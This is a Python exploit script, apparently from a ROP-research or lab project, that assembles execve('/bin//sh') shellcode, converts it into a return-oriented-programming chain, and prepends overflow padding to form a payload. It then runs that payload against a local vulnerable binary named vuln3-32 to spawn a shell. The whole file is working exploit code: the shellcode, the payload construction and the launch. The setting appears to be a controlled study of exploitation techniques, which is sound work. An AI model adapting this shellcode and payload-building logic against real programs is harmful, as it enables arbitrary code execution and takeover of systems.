"""
M4 demo/verification: hand-assemble a small execve("/bin//sh") shellcode
(deliberately restricted to the instruction subset shellcode_to_rop
supports -- see that file's docstring), translate it to a ROP chain with
shellcode_to_rop, and run it exactly as M2's exploits were run. Shows the
same execve effect achieved via generic instruction-by-instruction gadget
translation, rather than M2's purpose-built chain-assembly logic.

Note: the memory-write lines below use "mov [edx], eax" rather than
"mov dword [edx], eax". With the "dword" size-override keyword present,
this pwntools/binutils combination's Intel-syntax parser mis-encodes a
bare "[edx]" (no explicit displacement) as "[edx+4]" -- confirmed by an
isolated test comparing both forms' actual output bytes. Dropping the
redundant size keyword (destination size is already implied by the
32-bit eax source register) assembles correctly as a plain disp-0 write.
"""
import os
import shutil
import tempfile

from pwn import asm, context, process

from offset_finder import find_offset
from shellcode_to_rop import shellcode_to_rop

BINARY = os.path.abspath('../targets/vuln3-32')
DATA = 0x080da060


def build_shellcode(data_addr):
    context.arch = 'i386'
    incs = '\n'.join(['inc eax'] * 11)
    asm_src = f"""
    mov edx, {data_addr}
    mov eax, 0x6e69622f
    mov [edx], eax

    mov edx, {data_addr + 4}
    mov eax, 0x68732f2f
    mov [edx], eax

    mov edx, {data_addr + 8}
    xor eax, eax
    mov [edx], eax

    mov edx, {data_addr + 12}
    mov eax, {data_addr}
    mov [edx], eax

    mov edx, {data_addr + 16}
    xor eax, eax
    mov [edx], eax

    mov ebx, {data_addr}
    mov ecx, {data_addr + 12}
    mov edx, {data_addr + 16}
    xor eax, eax
    {incs}
    int 0x80
    """
    return asm(asm_src)


def main():
    original_cwd = os.getcwd()
    scratch_dir = tempfile.mkdtemp(dir=os.path.expanduser('~'))
    try:
        local_binary = os.path.join(scratch_dir, os.path.basename(BINARY))
        shutil.copy(BINARY, local_binary)
        os.chmod(local_binary, 0o755)
        os.chdir(scratch_dir)

        offset = find_offset(local_binary)
        shellcode = build_shellcode(DATA)
        print(f"hand-written shellcode: {len(shellcode)} bytes")

        chain = shellcode_to_rop(local_binary, shellcode)
        print(f"translated chain: {len(chain)} bytes, "
              f"{len(chain) // 4} gadget addresses")

        payload = b'A' * offset + chain
        with open('exploit_payload', 'wb') as f:
            f.write(payload)

        p = process([local_binary, 'exploit_payload'])
        p.sendline(b'id')
        out = p.recvall(timeout=2)
        print(out)

        if p.poll() == -11:
            core = p.corefile
            print(f"EIP=0x{core.eip:08x} ESP=0x{core.esp:08x} "
                  f"EAX=0x{core.eax:08x} EBX=0x{core.ebx:08x} "
                  f"ECX=0x{core.ecx:08x} EDX=0x{core.edx:08x}")
        else:
            print(f"exited cleanly (code {p.poll()})")
    finally:
        os.chdir(original_cwd)
        shutil.rmtree(scratch_dir, ignore_errors=True)


if __name__ == '__main__':
    main()
